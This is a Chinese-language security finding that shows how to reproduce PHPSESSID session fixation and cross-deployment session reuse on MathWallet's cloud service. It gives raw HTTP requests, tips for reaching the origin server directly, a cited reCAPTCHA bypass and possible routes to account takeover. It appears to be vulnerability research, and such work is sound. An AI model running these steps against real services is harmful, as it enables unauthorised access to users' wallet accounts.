# MathWallet cloud.mathwallet.org 自选 PHPSESSID 会话固定（跨部署会话可移植）

## 前置条件

1. 目标可达：cloud.mathwallet.org（源站 47.243.103.241 + SNI cloud.mathwallet.org）。DNS 被污染或前置 CloudFront 挂停服公告时，用 `--connect-to`/`--resolve` 保留 Host/SNI，或 raw CONNECT + TLS 自写客户端直打源站。
2. 一个自控邮箱，能收 6 位验证码。发码接口 `/api/apiTools/generateEmailCode` 有 Google reCAPTCHA v2 门（音频挑战可自动绕过，见 KB 809 / finding#278）。
3. 客户端能自行指定 PHPSESSID Cookie（26 位小写字母数字，如 `fixq7m2k9v4t1r6s3n8b5c0d2e`）。
4. 注意：`?PHPSESSID=` 走 URL 参数**不生效**（`session.use_only_cookies=1`），必须走 Cookie 头。

## 步骤与判据

### 0) 确认服务端从未签发该会话 ID

```http
POST /api/apiTools/generateEmailCode?v=1.1 HTTP/1.1
Host: cloud.mathwallet.org
Content-Type: application/json;charset=UTF-8
Cookie: PHPSESSID=fixq7m2k9v4t1r6s3n8b5c0d2e

{"data":"<envelope: humanCheckMode=google + recaptcha_code + 目标邮箱>"}
```

判据：`200` + `{"success":true,"data":[],"message":"Succeeded"}`，响应头**无任何 PHPSESSID Set-Cookie**。
若服务端回 `Set-Cookie: PHPSESSID=<新值>` 且与请求值不同 → 该缺陷不成立（strict mode / 已修复）。

### 1) 登录时服务端采纳自选 ID 并原样回显

```http
POST /api/apiUser/userReg?v=2.0 HTTP/1.1
Host: cloud.mathwallet.org
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=fixq7m2k9v4t1r6s3n8b5c0d2e

account=<TEST_EMAIL>%40<domain>&verify=<6位验证码>
```

判据：`200`，`data.success=true`，且 `data.sessionID` **等于请求的自选值**；`Set-Cookie` 只有 `uuID=…` 之类，无 PHPSESSID。
回显中的 `accessToken` 属凭据，记录时脱敏为 `<REDACTED>`；`userData` 含 ID / uID / publicKey。

### 2) 最快登录态判别（无需签名）

```http
POST /api/apiUser/updateEmail?v=2.0&lang=en HTTP/1.1
Host: cloud.mathwallet.org
Cookie: PHPSESSID=fixq7m2k9v4t1r6s3n8b5c0d2e
Content-Length: 0
```

- 自选会话已绑定用户 → `{"success":false,"data":{"errCode":8001},"message":"Invalid Params"}`
- 随机未使用值（对照）→ `{"success":false,"data":{"errCode":8005},"message":"Your session has expired. Please log in again."}`

判据：8001 = 已认证但缺参数；8005 = 未登录。这条阴性对照是排除「任意值放行」的关键。

### 3) 回读已认证数据（带签名接口）

```http
GET /api/apiVpos/mine?v=1.0&lang=en&time=<t>&nonce=<n> HTTP/1.1
Host: cloud.mathwallet.org
DEVICETOKEN: <sign>
Cookie: PHPSESSID=fixq7m2k9v4t1r6s3n8b5c0d2e
```

判据：`success=true`，`account.address` / `account.invite_code` 与注册返回的 publicKey/uID 一致，确认会话被正确绑定且可反复使用。

### 4) 跨部署会话复用（s1.mathwallet.org，HTTP 80）

```http
GET /index.php HTTP/1.1
Host: s1.mathwallet.org
X-Rewrite-URL: /apiVpos/mine?v=1.0&lang=en&time=<t>&nonce=<n>
DEVICETOKEN: <sign>
Cookie: PHPSESSID=fixq7m2k9v4t1r6s3n8b5c0d2e
```

判据：`200` 且返回**同一** `account.address`；随机 PHPSESSID 对照 → 8005。
结论：两台部署共享会话存储，cloud 侧认证会话可直接移植到 s1 使用。

## 影响边界（务必区分「已证明」与「未证明」）

- 已证明：服务端接受客户端自选 PHPSESSID、登录后不轮换、原样回显 sessionID；会话跨部署可移植。
- **未**证明：完整会话劫持需要「把攻击者选定的会话值写进受害者浏览器」的通道。本次核查 s1 / cloudwithdraw / swap / app_session / www 的 Set-Cookie，全部为 host-only（无 `Domain=.mathwallet.org`），未找到 cookie 预置通道，因此**不主张**任意登录成立。
- 升级路径：若后续发现能写 `.mathwallet.org` 域 cookie 的注入点（Set-Cookie 属性注入、子域 XSS、开放重定向配合等），即可把本缺陷升级为会话固定 → 账号接管。

## 常见假阴性原因

1. 用 `?PHPSESSID=` URL 参数打：不生效，服务端会下发全新会话并返回 8005 —— 必须走 Cookie 头。
2. 未带 DEVICETOKEN 签名去打 `/api/apiVpos/*`：被拒，容易被误判为「会话无效」；用 updateEmail 空 body 的 8001/8005 先判登录态。
3. 没过 reCAPTCHA 就调 generateEmailCode：发码失败，误判接口不可用。
4. 只看到 8001 就认为能读任意账号：8001 只说明该会话已绑定某用户，身份是由登录动作绑定的，不代表越权。
5. 直连失败 ≠ 文件/接口不存在：本环境需区分直连与代理，必要时 `--noproxy '*'` 或 raw CONNECT 直打源站 IP。